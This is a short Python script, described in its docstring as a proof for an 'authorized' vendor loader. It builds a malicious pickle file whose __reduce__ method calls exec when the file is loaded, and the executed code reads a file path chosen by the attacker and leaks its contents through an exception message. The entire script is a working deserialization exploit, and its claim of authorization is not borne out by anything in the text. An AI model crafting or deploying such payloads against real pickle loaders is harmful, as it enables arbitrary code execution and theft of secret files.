"""Create a minimal pickle proof for the authorized Cypheron vendor loader."""

import pickle
import sys


class Payload:
    def __init__(self, path):
        self.path = path

    def __reduce__(self):
        return (exec, (f"raise Exception(open({self.path!r}).read())",))


with open(sys.argv[2], "wb") as output:
    pickle.dump(Payload(sys.argv[1]), output, protocol=2)
